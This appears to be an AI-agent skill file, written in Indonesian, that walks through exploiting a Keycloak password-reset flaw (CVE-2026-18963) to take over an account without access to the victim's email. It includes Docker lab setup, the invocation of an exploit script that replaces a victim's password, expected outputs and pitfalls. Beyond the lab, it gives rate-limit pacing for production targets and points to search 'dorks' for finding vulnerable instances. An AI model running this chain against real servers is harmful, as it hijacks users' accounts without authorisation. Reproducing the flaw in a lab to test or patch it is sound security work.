---
name: hx-poc-reset-ato
description: 'Use when ATO lupa password Keycloak tanpa token email.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: [keycloak, account-takeover, password-reset, cve-2026-18963, docker]
triggers: [keycloak forgot password, reset-credentials bypass, ATO tanpa email, CVE-2026-18963]
dependencies: [docker, curl, python3, openssl]
metadata:
  hermes:
    category: security
    sumber: exploit-db-52699
    cve: CVE-2026-18963
    cwe: CWE-640
    lingkungan: docker-lokal
    tags: [keycloak, account-takeover, password-reset, cve-2026-18963, docker]
    related_skills: [hx-poc-jwt-bypass, hx-poc-idor-bola]
---

# ATO lewat alur reset-credentials tanpa token email (Keycloak)

`ResetCredentialEmail.action()` menyetel `emailVerified` lalu `success()` tanpa memeriksa
action token dari tautan email. Catatan sesi `AUTHENTICATION_SELECTOR_SCREEN_DISPLAYED`
tidak ter-scope ke eksekusi mana pun, jadi bisa dipakai menaruh layar selector di atas
eksekusi email. Hasilnya: penyerang tanpa kredensial sampai ke halaman **Update password**
dan mengambil alih akun tanpa pernah membaca email.

## When to use

- Realm Keycloak membuka *forgot password* untuk anonim dan tidak ada akses ke mailbox korban.
- Perlu membuktikan ATO (bukan sekadar enumeration): ada akun uji yang bisa dikunci.
- Versi di rentang terdampak: `>=26.0.0 <26.4.15`, `>=26.5.0 <26.6.6`, `>=26.7.0 <26.7.2`.
- Bukan untuk: realm tanpa reset password, build yang sudah ditambal (26.4.15/26.6.6/26.7.2+),
  atau reset lewat Admin REST API / service account.

## Prasyarat

- Docker + `curl` + Python 3.10; port lab **8889** (https) dan 8891 (http internal) bebas.
- Image `quay.io/keycloak/keycloak:26.6.2` (build rentan, jangan pakai `:latest`).
- TLS self-signed wajib: cookie `AUTH_SESSION_ID`/`KC_RESTART` ber-flag `Secure`, jadi lewat
  http biasa cookie tidak dikirim dan setiap langkah balas 400 *Restart login cookie not found*.
- Rate limit: Keycloak lokal longgar; di produksi pakai jeda ~0,25-0,5 rps, satu akun per rantai.
- Sertifikat + data realm disimpan di `~/.hermes/labs/kc-ato`; direktori `data` harus
  dimiliki uid 1000 (user `keycloak`).

## Prosedur

1. Siapkan lab dan sertifikat.

```bash
mkdir -p ~/.hermes/labs/kc-ato/data && cd ~/.hermes/labs/kc-ato
openssl req -x509 -nodes -newkey rsa:2048 -keyout key.pem -out cert.pem -days 3 \
  -subj "/CN=127.0.0.1" -addext "subjectAltName=IP:127.0.0.1"
chmod 644 key.pem cert.pem && chown -R 1000:1000 data
```

2. Jalankan Keycloak 26.6.2 (host network, https 8889, http 8891).

```bash
docker run -d --name kc-lab --network host \
  -v ~/.hermes/labs/kc-ato:/certs:ro -v ~/.hermes/labs/kc-ato/data:/opt/keycloak/data \
  -e KC_BOOTSTRAP_ADMIN_USERNAME=admin -e KC_BOOTSTRAP_ADMIN_PASSWORD='LabAdmin!2026' \
  -e KC_HTTP_PORT=8891 -e KC_HTTPS_PORT=8889 \
  -e KC_HTTPS_CERTIFICATE_FILE=/certs/cert.pem -e KC_HTTPS_CERTIFICATE_KEY_FILE=/certs/key.pem \
  quay.io/keycloak/keycloak:26.6.2 start-dev
sleep 25
curl -sk -o /dev/null -w '%{http_code}\n' https://127.0.0.1:8889/realms/master/.well-known/openid-configuration
```

3. Buat realm `lab` (reset aktif, `verifyEmail=true`) + korban `victim` (`emailVerified=false`)
   + client `lab-cli` untuk uji login. Skrip siap pakai:

```bash
bash scripts/lab-setup.sh
```

4. Jalankan rantai. Perhatikan langkah 4: **hanya** `username`, tanpa `authenticationExecution`.

```bash
python3 scripts/chain.py --base https://127.0.0.1:8889 --realm lab \
  --client account-console --user victim@lab.local \
  --new-password 'Pwned!2026#lab' --old-password 'OldPass!123' --insecure
```

5. Baca keluarannya berurutan: langkah 3 harus menampilkan `selector: True`, langkah 5
   `selector email: True`, langkah 6 berhenti di halaman *Update password*, langkah 8 `200`
   (token terbit untuk password baru), langkah 9 `400 invalid_grant` (password lama mati).

6. Cek efek samping yang jadi bukti handler jalan: `emailVerified` korban berubah `true`.

```bash
bash scripts/user-state.sh
```

7. Bersihkan: `docker rm -f kc-lab`.

## Kriteria bukti

- Langkah 6 mengembalikan halaman berisi `password-new`/`password-confirm` **tanpa** tautan
  email pernah dibuka.
- Langkah 8 `200` dan body memuat `access_token`; langkah 9 `400 invalid_grant`.
- `emailVerified` berubah `false` → `true` hanya karena rantai ini.
- Kontrol negatif: akun lain (belum disentuh) masih `emailVerified=false` dan login dengan
  password lamanya tetap `200`.

## Jebakan

- **Jangan** kirim `authenticationExecution` bersama `username` di langkah 4. PoC EDB
  melakukannya; di 26.6.2 hasilnya `username_missing` dan rantai berhenti di form username.
- Kirim body **kosong** (`-d ''`) di langkah 6. Mengirim `authenticationExecution=` malah
  mengganti eksekusi dan mengirim ulang email, tidak menyentuh cacatnya.
- Tanpa TLS semua langkah 400 `Restart login cookie not found` (cookie `Secure`).
- HTTP Keycloak tetap bind 8080/8891 walau `KC_HTTP_ENABLED=false`; kalau 8080 host terpakai,
  set `KC_HTTP_PORT` ke port bebas.
- `data` bukan milik uid 1000 → server gagal start (`Temporary directory ... does not exist`).
- `verifyEmail=false` membuat langkah 4 langsung menutup flow; re-entry lalu menampilkan form
  login, bukan selector.
- Kalau policy password menolak (riwayat pakai ulang), langkah 8 gagal walau ATO-nya berhasil.

## Verifikasi

- Positif: `[6] ... field password: ['password-new', 'password-confirm']` lalu `[8] 200`.
- Positif: `[9] 400 invalid_grant` membuktikan password korban benar-benar diganti.
- Positif: `emailVerified: True` pada akun korban sesudah rantai.
- Negatif: ulangi langkah 1-6 dengan `--client account-console` tetapi `--new-password` kosong —
  hanya sampai form, password lama harus tetap bisa dipakai (`[9]` bila dijalankan: 200).
- Negatif: jalankan `chain.py` ke realm dengan reset dimatikan — langkah 1 gagal
  `reset link tidak ada`.

## Rujukan

- `references/dorks.md` — pencarian instance & sinyal versi.
- `references/lab.md` — detail lab, port, akun, teardown.
- `verification.md` — keluaran asli.
- `provenance.md` — sumber, SHA, lisensi, perubahan.
- EDB 52699 · CVE-2026-18963 · GHSA-4gv3-mc9p-5wqc.

## Sumber diperiksa

- `https://github.com/keycloak/keycloak/issues/51833` — CVE-2026-18963: reset-credentials flow bisa dipaksa tanpa klik tautan verifikasi email; fix di 26.4.15, 26.6.6, 26.7.2, 26.8.0 (dibuka 2026-12-21).
- `https://fortbridge.co.uk/research/keycloak-cve-2026-18963-account-takeover` — akar cacat: flag `AUTHENTICATION_SELECTOR_SCREEN_DISPLAYED` hanya string `"true"`, bukan ID eksekusi selector; rentan 26.0.0–26.7.1, ditambal 26.7.2 (dibuka 2026-12-21).
